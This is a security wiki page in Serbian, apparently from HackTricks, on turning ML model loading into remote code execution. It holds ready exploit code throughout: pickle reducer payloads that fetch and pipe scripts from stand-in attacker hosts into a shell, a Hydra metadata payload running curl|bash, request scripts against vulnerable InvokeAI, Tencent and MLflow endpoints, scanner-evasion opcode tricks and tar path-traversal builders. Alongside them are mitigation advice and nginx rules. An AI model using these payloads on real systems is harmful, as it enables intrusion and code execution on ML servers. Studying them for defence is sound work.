# <span class="translation-source-anchor" id="models-rce"></span>Modeli RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Učitavanje modela u RCE

Modeli mašinskog učenja se obično dele u različitim formatima, kao što su ONNX, TensorFlow, PyTorch itd. Ovi modeli mogu da se učitaju na računare programera ili u produkcione sisteme kako bi se koristili. Modeli obično ne bi trebalo da sadrže zlonamerni kod, ali postoje slučajevi u kojima se model može koristiti za izvršavanje proizvoljnog koda na sistemu kao predviđene funkcionalnosti ili zbog ranjivosti u biblioteci za učitavanje modela.

Sledeća tabela navodi reprezentativne ranjivosti u ovoj kategoriji:

| **Okvir / alat**        | **Ranjivost (CVE ako je dostupan)**                                                    | **Vektor za RCE**                                                                                                                           | **Reference**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Neispravna deserializacija u* `torch.load` **(CVE-2025-32434)**                                                              | Zlonamerni pickle u kontrolnoj tački modela dovodi do izvršavanja koda (zaobilazeći zaštitu `weights_only`)                                        | |
| PyTorch **TorchServe**      | *ShellTorch* – **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF + preuzimanje zlonamernog modela dovodi do izvršavanja koda; RCE putem Java deserializacije u API-ju za upravljanje                                        | |
| **NVIDIA Merlin Transformatori4Rec** | Nebezbedna deserializacija kontrolne tačke putem `torch.load` **(CVE-2025-23298)**                                           | Nepouzdana kontrolna tačka aktivira pickle reduktor tokom `load_model_trainer_states_from_checkpoint` → izvršavanje koda u ML radniku            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (SQLite/Redis čuvari kontrolnih tačaka) | SQLi + nebezbedna MessagePack ekstenzija za obradu **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | Korisnički kontrolisani ključ `filter` ubacuje SQL/JSON-path sintaksu, `UNION SELECT` falsifikuje red lažne kontrolne tačke, a zatim deserializacija pomoću `msgpack` uvozi i poziva Python kod koji je odabrao napadač | [Check Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (nebezbedan YAML) <br> **CVE-2024-3660** (Keras Lambda)                                                      | Učitavanje modela iz YAML-a koristi `yaml.unsafe_load` (izvršavanje koda) <br> Učitavanje modela sa slojem **Lambda** pokreće proizvoljan Python kôd          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (parsiranje TFLite-a)                                                                                          | Pažljivo napravljen `.tflite` model izaziva prekoračenje celog broja → oštećenje hip memorije (moguće daljinsko izvršavanje koda)                                                      | |
| **Scikit-learn** (Пајтон)   | **CVE-2020-13092** (joblib/serijalizacija)                                                                                           | Učitavanje modela pomoću `joblib.load` izvršava pickle sa napadačevim sadržajem `__reduce__`                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (nebezbedan `np.load`) *osporavano*                                                                              | `numpy.load` je podrazumevano dozvoljavao nizove objekata serijalizovane pomoću pickle-a – zlonameran `.npy/.npz` pokreće kôd                                            | |
| **ONNX / ONNX okruženje za izvršavanje**     | **CVE-2022-25882** (prolazak kroz direktorijume) <br> **CVE-2024-5187** (prolazak kroz tar arhivu)                                                    | Putanja do spoljašnjih težina ONNX modela može izaći iz direktorijuma (čitanje proizvoljnih datoteka) <br> Zlonamerna tar arhiva ONNX modela može da prepiše proizvoljne datoteke (što može dovesti do daljinskog izvršavanja koda) | |
| ONNX Runtime (rizik u dizajnu)  | *(Nema CVE-a)* ONNX prilagođene operacije / tok kontrole                                                                                    | Model sa prilagođenim operatorom zahteva učitavanje napadačevog nativnog koda; složeni grafovi modela zloupotrebljavaju logiku da bi izvršili neželjene proračune   | |
| **сервер NVIDIA Triton**    | **CVE-2023-31036** (prolazak kroz direktorijume)                                                                                          | Korišćenje API-ja za učitavanje modela sa omogućenim `--model-control` omogućava prolazak kroz relativne putanje radi upisivanja datoteka (npr. prepisivanje datoteke `.bashrc` radi daljinskog izvršavanja koda)    | |
| **GGML (format GGUF)**      | **CVE-2024-25664 … 25668** (višestruka prekoračenja hip memorije)                                                                         | Neispravna datoteka GGUF modela izaziva prekoračenja bafera hip memorije u parseru, omogućavajući izvršavanje proizvoljnog koda na sistemu žrtve                     | |
| **Keras (stariji formati)**   | *(Nema novog CVE-a)* Zastareli Keras H5 model                                                                                         | Zlonamerni HDF5 (`.h5`) model sa kodom Lambda sloja i dalje izvršava kod pri učitavanju (Keras safe_mode ne obuhvata stari format – „napad degradacijom“) | |
| **Ostalo** (opšte)        | *Propust u dizajnu* – serijalizacija pomoću Pickle-a                                                                                         | Mnogi alati za mašinsko učenje (npr. formati modela zasnovani na pickle-u, Python `pickle.load`) izvršavaju proizvoljan kod ugrađen u datoteke modela ako se ne primene mere zaštite | |
| **NeMo / uni2TS / FlexTok (Hidra)** | Nepouzdani metapodaci prosleđeni funkciji `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Napadačem kontrolisani metapodaci/konfiguracija modela postavljaju `_target_` na proizvoljan pozivni objekat (npr. `builtins.exec`) → izvršava se pri učitavanju, čak i uz „bezbedne“ formate (`.safetensors`, `.nemo`, `config.json` iz repozitorijuma) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Pored toga, postoje modeli zasnovani na Python pickle-u, poput onih koje koristi [PyTorch](https://github.com/pytorch/pytorch/security), koji se mogu iskoristiti za izvršavanje proizvoljnog koda na sistemu ako se ne učitavaju sa `weights_only=True`. Zato svaki model zasnovan na pickle-u može biti naročito podložan ovakvim napadima, čak i ako nije naveden u gornjoj tabeli.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Zaobilaženje statičkih provera kontrolnih tačaka zasnovanih na pickle-u

Putanja za učitavanje modela koja poziva neograničeni `pickle.load()`, `joblib.load()` ili `torch.load(..., weights_only=False)` predstavlja tačku izvršavanja, a ne samo parser.<sup>[[22]](#references)</sup> U PyTorch-u 2.6, `torch.load()` podrazumevano koristi `weights_only=True` kada nije naveden prilagođeni pickle modul; primeri u nastavku zahtevaju neograničeni učitavač ili aplikaciju koja isključuje ovu zaštitu da bi učitala nepodržani objekat.<sup>[[4]](#references)</sup> Čist rezultat statičke analize ne menja tu granicu.<sup>[[21]](#references)</sup>

Pogledajte [deserijalizaciju Python pickle-a](../pentesting-web/deserialization/#pickle) za osnovni primitiv `__reduce__` i [Ficklingovu listu dozvoljenih ML uvoza](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling) za provere uvezenih modula tokom izvršavanja.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Registrujte pozivni objekat, a zatim ga razrešite pomoću `EXT2`

Pickle može da pozove `copyreg.add_extension` preko `REDUCE` i registruje par modul/naziv pod numeričkim kodom proširenja koji bira napadač. Kasniji `EXT2` razrešava taj kod u pozivni objekat, koji drugi `REDUCE` može da pozove. Zato kritični pozivni objekat nije operand opkoda `GLOBAL` ili `STACK_GLOBAL`. Binarly je ovo demonstrirao pomoću `multiprocessing.util.spawnv_passfds`; četiri od pet analiziranih skenera nisu ga otkrila, dok ga je SaferPickle detektovao. Izmena registra i razrešavanje pomoću `EXT2` odvijaju se u okviru iste operacije deserijalizacije pickle-a.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Ovo je skica opkoda, a ne potpuna kontrolna tačka: spoljašnji učitavač mora da prihvati okolni pickle tok. Скенер који тражи опасне позивљиве објекте само у операндима `GLOBAL` пропустиће касније тражење; скенер без подршке за `EXT2` може да откаже пре доношења закључка. Строга листа дозвољених вредности ипак би могла да одбије сам `copyreg.add_extension`.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Сакријте типове конструисаних кодних објеката иза обичних функција

Други pickle ланац може да добије `FunctionType` из `type(copy.copy)` и `CodeType` из `type(copy.copy.__code__)`, затим да од достављеног бајткода конструише кодни објекат, обавије га као функцију и позове. Објављена варијанта добија `__code__` преко `operator.methodcaller('__getattribute__', '__code__')`, тако да pickle не мора да увози ниједан од конструктора по имену. Распоред поља у `CodeType(...)` и бајткод зависе од верзије CPython-а; корисни терет направљен за други интерпретер може да откаже пре извршавања. SaferPickle је ипак означио демонстрирани пример, али му је снизио оцену на `suspicious`; остала четири оцењивана скенера су га пропустила.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Покрените друго учитавање модела из аргумента pickle-а

Спољни pickle може да позове `torch.storage._load_from_bytes` и као аргумент му проследи серијализовани модел који је доставио нападач. Та функција позива `torch.load(io.BytesIO(b), weights_only=False)`, па се угнежђени модел десеријализује без ограничења weights-only, иако се скенеру опкода највишег нивоа чини да су бајтови прослеђени једном позивљивом објекту. Спољно учитавање и даље мора да дозволи тај позивљиви објекат; `weights_only=True` не значи да ће га спољни pickle аутоматски прихватити. Скенери који не рекурзирају у угнежђене бајтове могу да пропусте унутрашњи ланац `GLOBAL`/`REDUCE`.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Разрешите име застарелог pickle модула у тренутку учитавања

За pickle протоколе ниже од 3, подразумевано подешавање Python-а `fix_imports=True` мапира референцу `GLOBAL` на `commands.run` у `subprocess.run` преко `_compat_pickle.IMPORT_MAPPING`. Зато скенер који упоређује дословни стринг модула са листом забрањених вредности за `subprocess` може да пропусти позивљиви објекат у време извршавања. За ово је потребан учитавач који задржава мапирање компатибилности и прихвата резултујуће аргументе позива.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Усмерите контролну тачку која није ZIP поред скенера који подржава само ZIP

Избор формата може да откаже независно од провере опкода: Binarly је открио да ModelScan 0.8.8 усмерава датотеке `.bin`, `.pt`, `.pth` и `.ckpt` ка скенеру за PyTorch који подржава само ZIP и прескаче pickle ток који није ZIP, уместо да пређе на скенер за обичан pickle. Такође је документовао застарели распоред TAR модела који `torch.load()` прихвата, али који ModelScan и JFrog нису прегледали. Ово су недостаци специфични за верзију скенера, а не одлике сваког скенера модела.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Извршите код пре него што статички парсер стигне до неисправног завршног дела

Скенер који у целости пролази кроз pickle помоћу `pickletools.genops()` може да избаци изузетак на скраћеном опкоду након важећег `REDUCE`. Нерестриктивни unpickler је већ позвао позивљиви објекат пре него што наиђе на тај завршни део, чак и ако се касније целокупно учитавање заврши изузетком. У описаном примеру, скраћени `BINUNICODE` се налазио непосредно иза извршавајућег `REDUCE`, због чега је `pickletools.genops()` отказао, иако се претходно већ догодио нежељени упис у датотеку. Ово заобилази скенер само ако он грешку при рашчлањивању третира као знак да је све безбедно или прескочи датотеку. Корисно је само када је споредни ефекат важан и без успешно враћеног модела; циљ који захтева довршено учитавање може да одбије артефакт.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Hydra метаподаци → RCE (ради и са safetensors)

`hydra.utils.instantiate()` увози и позива било који тачкасто наведен `_target_` у објекту конфигурације/метаподатака. Када библиотеке као што је Hugging Face Transformers проследе **непоуздане метаподатке модела** у `instantiate()`, нападач може да наведе позивљиву функцију и аргументе који се одмах извршавају током учитавања модела (без потребе за pickle-ом).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Пример корисног терета (ради у `.nemo` `model_config.yaml`, репозиторијумском `config.json` или `__metadata__` унутар `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Кључне тачке:
- Покреће се пре иницијализације модела у NeMo `restore_from/from_pretrained`, uni2TS HuggingFace кодерима и FlexTok учитавачима.
- Hydra-ина листа забрањених стрингова може се заобићи алтернативним путањама увоза (нпр. `enum.bltns.eval`) или именима која разрешава апликација (нпр. `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- FlexTok такође рашчлањује метаподатке претворене у стринг помоћу `ast.literal_eval`, што омогућава DoS (прекомерну потрошњу CPU-а/меморије) пре позива Hydra-е.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕  RCE у InvokeAI преко `torch.load` (CVE-2024-12029)

`InvokeAI` је популаран веб-интерфејс отвореног кода за Stable-Diffusion. Верзије **5.3.1 – 5.4.2** излажу REST крајњу тачку `/api/v2/models/install` која корисницима омогућава да преузимају и учитавају моделе са произвољних URL адреса.<sup>[[1]](#references)</sup>

Интерно, крајња тачка на крају позива:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Када је достављена датотека **PyTorch контролна тачка (`*.ckpt`)**, `torch.load` врши **десеријализацију pickle-а**.  Пошто садржај долази директно са URL адресе коју контролише корисник, нападач може да угради злонамерни објекат са прилагођеном методом `__reduce__` у контролну тачку; метода се извршава **током десеријализације**, што доводи до **удаљеног извршавања кода (RCE)** на InvokeAI серверу.

Рањивости је додељен идентификатор **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Преглед корака експлоатације

1. Направите злонамерну контролну тачку:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Поставите `payload.ckpt` на HTTP сервер који контролишете (нпр. `http://ATTACKER/payload.ckpt`).
3. Покрените рањиву крајњу тачку (аутентификација није потребна):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Када InvokeAI преузме датотеку, позива `torch.load()` → покреће се `os.system` гаджет и нападач добија могућност извршавања кода у контексту InvokeAI процеса.

Готов експлоит: модул **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` аутоматизује цео поступак.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Услови

•  InvokeAI 5.3.1-5.4.2 (podrazumevana vrednost zastavice za skeniranje **false**)
•  `/api/v2/models/install` je dostupan napadaču
•  Proces ima dozvole za izvršavanje komandi ljuske

#### <span class="translation-source-anchor" id="mitigations"></span>Мере ублажавања

* Nadogradite na **InvokeAI ≥ 5.4.3** – zakrpa podrazumevano postavlja `scan=True` i obavlja skeniranje na malver pre deserijalizacije.<sup>[[2]](#references)</sup>
* Za rečnike stanja tenzora koristite dokumentovani API `torch.load(file, weights_only=True)`.<sup>[[26]](#references)</sup> Ovo ograničava raspakivanje objekata, ali ne sprečava uskraćivanje usluge.<sup>[[4]](#references)</sup>
* Sprovodite liste dozvoljenih izvora modela / potpise i pokrećite uslugu uz najmanje potrebne privilegije.

> ⚠️ Imajte na umu da je **svaki** format zasnovan na Python pickle-u (uključujući mnoge datoteke `.pt`, `.pkl`, `.ckpt`, `.pth`) inherentno nebezbedan za deserijalizaciju iz nepouzdanih izvora.

---

Za starije verzije InvokeAI-ja iza obrnutog proksija, dodajte ova pravila u postojeću lokaciju proksija za instalaciju modela. Nginx se zaustavlja na prvom pravilu koje se podudara, zato lista dozvoljenih za CI mora da prethodi pravilu `deny all`; ako ih obrnete, blokiraćete i CI klijente.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 RCE u NVIDIA Merlin Transformers4Rec putem nebezbednog `torch.load` (CVE-2025-23298)

NVIDIA Transformers4Rec (deo Merlin-a) izložio je nebezbedan učitavač kontrolnih tačaka koji je direktno pozivao `torch.load()` nad putanjama koje je dostavio korisnik. Pošto se `torch.load` oslanja na Python `pickle`, kontrolna tačka pod kontrolom napadača može da izvrši proizvoljan kod putem reduktora tokom deserijalizacije.<sup>[[5]](#references)</sup>

Ranjiva putanja (pre ispravke): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Zašto ovo dovodi do RCE-a: U Python pickle-u, objekat može da definiše reduktor (`__reduce__`/`__setstate__`) koji vraća pozivljivi objekat i argumente. Pozivljivi objekat se izvršava tokom raspakivanja pickle-a. Ako se takav objekat nalazi u kontrolnoj tački, izvršava se pre upotrebe bilo kakvih težina.

Primer minimalne zlonamerne kontrolne tačke:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Načini isporuke i opseg štete:
- Trojanizovane kontrolne tačke/m modeli koji se dele putem repozitorijuma, skladišta ili registara artefakata
- Automatizovani cevovodi za nastavak rada/primenu koji automatski učitavaju kontrolne tačke
- Izvršavanje se odvija unutar radnika za obuku/zaključivanje, često uz povišene privilegije (npr. root u kontejnerima)

Ispravka: Commit [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) zamenio je direktni poziv `torch.load()` ograničenim deserijalizatorom sa listom dozvoljenih elemenata, implementiranim u `transformers4rec/utils/serialization.py`. Novi učitavač proverava tipove/polja i sprečava pozivanje proizvoljnih funkcija tokom učitavanja.<sup>[[7]](#references)</sup>

Preporuke za zaštitu posebno za PyTorch kontrolne tačke:
- Ne raspakujte pickle iz nepouzdanih podataka. Kad god je moguće, prednost dajte formatima koji ne mogu da izvršavaju kod, kao što su [Safetensors](https://huggingface.co/docs/safetensors/index) ili ONNX.
- Ako morate da koristite PyTorch serijalizaciju, obavezno podesite `weights_only=True` (podržano u novijim verzijama PyTorch-a) ili koristite prilagođeni unpickler sa listom dozvoljenih elemenata, sličan zakrpi za Transformers4Rec.<sup>[[4]](#references)</sup>
- Sprovodite proveru porekla/potpisa modela i izolujte deserijalizaciju u peskovniku (seccomp/AppArmor; korisnik koji nije root; ograničen sistem datoteka i bez odlaznog mrežnog saobraćaja).
- Pratite neočekivane podređene procese koje pokreću ML usluge tokom učitavanja kontrolne tačke; pratite upotrebu `torch.load()`/`pickle`.

POC i reference na ranjivost/zakrpu:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Ranjivi učitavač pre zakrpe: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC zlonamernog kontrolnog punkta: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Učitavač nakon zakrpe: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Primer – pravljenje zlonamernog PyTorch modela

- Kreirajte model:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Učitajte model:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Deserijalizacija Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

Tencentov FaceDetection-DSFD izlaže krajnju tačku `resnet` koja deserijalizuje podatke pod kontrolom korisnika. ZDI je potvrdio da udaljeni napadač može da navede žrtvu da učita zlonamernu stranicu/datoteku, da ona pošalje posebno oblikovan serijalizovan blob toj krajnjoj tački i pokrene deserijalizaciju sa privilegijama `root`, što dovodi do potpunog kompromitovanja sistema.

Tok eksploatacije podseća na tipičnu zloupotrebu pickle-a:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Svaki gadžet dostupan tokom deserijalizacije (konstruktori, `__setstate__`, povratni pozivi okvira itd.) može se na isti način zloupotrebiti, bez obzira na to da li je prenos obavljen putem HTTP-a, WebSocket-a ili datoteke smeštene u direktorijum koji se nadgleda.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>LangGraph SQLi u kontrolnoj tački → RCE putem MessagePack-a

Ovaj lanac napada je zanimljiv zato što napadač **ne mora da otpremi zlonamernu datoteku modela**. Umesto toga, aplikacija izlaže **API za trajno čuvanje stanja AI agenta** (`get_state_history(..., filter=...)`), a korisnički unos dospeva do graditelja upita kontrolne tačke.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. Strukturna SQLi u filterima metapodataka

Ranjivi obrazac za SQLite izgledao je ovako:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Vrednost se prosleđuje kasnije, ali se `query_key` nadovezuje u **nisci putanje JSON-a**, pa `'` unutar ključa rečnika izlazi iz `'$.{query_key}'` i ubacuje SQL. Ista pouka važi za **JSON putanje, identifikatore, operatore, `LIMIT` i TTL polja**: rezervisana mesta štite samo vrednosti, ne i strukturnu sintaksu upita.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` može da cilja nizvodne odredišne tačke, a ne samo krađu podataka

Upit vraća `type` i bajtove serijalizovanog `checkpoint`, koje kasnije obrađuju:

```python
self.serde.loads_typed((type, checkpoint))
```

To znači da SQLi u klauzuli `WHERE` može da ubaci **lažni red rezultata**:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Ako kasniji kod parsira, deserijalizuje, upisuje ili izvršava bilo koju izabranu kolonu, mapirajte te kolone na njihove odredišne tačke. U ovom slučaju lažni red pretvara SQLi u **deserijalizaciju pod kontrolom napadača**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Nebezbedne MessagePack ekstenzije jednake su gadžetima za izvršavanje koda

LangGraph-ova putanja `msgpack` koristila je prilagođenu ekstenziju koja je raspakivala ugnježdenu torku i izvršavala:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Dakle, MessagePack objekat ekstenzije kodiran tako da predstavlja nešto ekvivalentno `("os", "system", "id > /tmp/pwned")` uvozi `os`, pronalazi `system` i pokreće komandu. Pri proveri AI okvira pregledajte **prilagođene MessagePack/JSON/pickle funkcije za ponovno oživljavanje** i potražite dinamički uvoz, refleksiju ili proizvoljno pozivanje funkcija.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Praktičan obrazac za proveru okvira za agente

Proverite svaki korisnički kontrolisan unos koji dospeva do:
- API-ja za istoriju stanja / memoriju / ponovnu reprodukciju / nabrajanje kontrolnih tačaka
- graditelja strukturiranih filtera koji generišu SQL ili fragmente Redis upita
- prilagođenih deserijalizatora (`pickle`, `msgpack`, `json` kuke objekata, YAML konstruktori)
- putanja za oporavak koje veruju redovima vraćenim iz sloja za trajno čuvanje

Ovaj konkretan lanac uticao je na samostalno hostovana LangGraph okruženja koja koriste kontrolne tačke **SQLite** ili **Redis** , kada su nepoverljivi korisnici mogli da kontrolišu `filter`. Zakrpane verzije navedene u obelodanjivanju bile su `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` i `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Prepisivanje MLflow PyFunc artefakta radi RCE-a putem pickle-a

MLflow PyFunc kreiran iz `PythonModel` može da sačuva serijalizovani objekat kao `python_model.pkl`. Metapodaci modela navode `mlflow.pyfunc.model` kao njegov učitavač, a implementacija MLflow-a koristi ovaj naziv datoteke za sačuvani Python model. Zbog toga pristup za pisanje u skladište artefakata može dovesti do izvršavanja koda u drugoj aplikaciji koja kasnije učita model.<sup>[[17]](#references)[[18]](#references)</sup>

Korisni lanac je **dozvola za upis artefakta → zamena pickle-a → navođenje potrošača inferencije da ga ponovo učita**. Za eksperiment koji koristi proksi koren `mlflow-artifacts:/...`, nabrojte putanju do artefakta eksperimenta, pokretanja i modela. Server za praćenje izlaže `GET` i `PUT` na `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Minimalni reducer može da izvrši komandu čim potrošač deserijalizuje artefakt pomoću pickle-a. Generisanje korisnog tereta pomoću verzije Pythona navedene u `MLmodel` izbegava probleme sa kompatibilnošću.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Pokrenite operaciju koja **učitava postojeći model**, kao što su predviđanje, ocenjivanje ili postavljanje. Nemojte prvo ponovo obučavati model, jer obuka može da zameni zlonamerni artefakt novim modelom. Greška aplikacije ne isključuje eksploataciju: reducer vraća celobrojni izlazni status komande umesto upotrebljivog modela. Počnite od uočljivog sporednog efekta, kao što je ICMP ili HTTP povratni poziv, a zatim ga zamenite konačnim korisnim teretom.<sup>[[20]](#references)</sup>

Tokom procene razlikujte dozvolu za kreiranje pokretanja od dozvole za prepisivanje artefakata koji pripadaju drugom pokretanju. Pregledajte autentifikaciju i dozvole za ažuriranje po pokretanju, proverite neočekivane izmene datoteke `python_model.pkl` i tretirajte poreklo i integritet modela kao deo granice izvršavanja. Aktuelni MLflow kod podržava i podešavanje opcije `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` i preporučuje artefakte modela iz koda umesto učitavanja cloudpickle podataka.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Izloženi serveri modela i ML infrastruktura

Učitavanje zlonamernog modela nije jedini način za izvršavanje koda na ML infrastrukturi. API-ji za slanje poslova, krajnje tačke za proveru koda i preuzimanje modela iz registra modela samostalno hostovanih AI usluga mogu dovesti do izvršavanja koda bez ikakve datoteke modela. Pogledajte [Izložene samostalno hostovane AI usluge](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Modeli do napada prolaskom kroz putanje

Kao što je navedeno u [**ovom blog postu**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), većina formata modela koje koriste različiti AI okviri zasniva se na arhivama, obično `.zip`. Zato je možda moguće zloupotrebiti ove formate za izvođenje napada prolaskom kroz putanje, što omogućava čitanje proizvoljnih datoteka sa sistema na kojem se model učitava.<sup>[[16]](#references)</sup>

Na primer, sledećim kodom možete da napravite model koji će prilikom učitavanja kreirati datoteku u direktorijumu `/tmp`:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Ili sledećim kodom možete da napravite model koji će prilikom učitavanja kreirati simboličku vezu ka direktorijumu `/tmp`:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
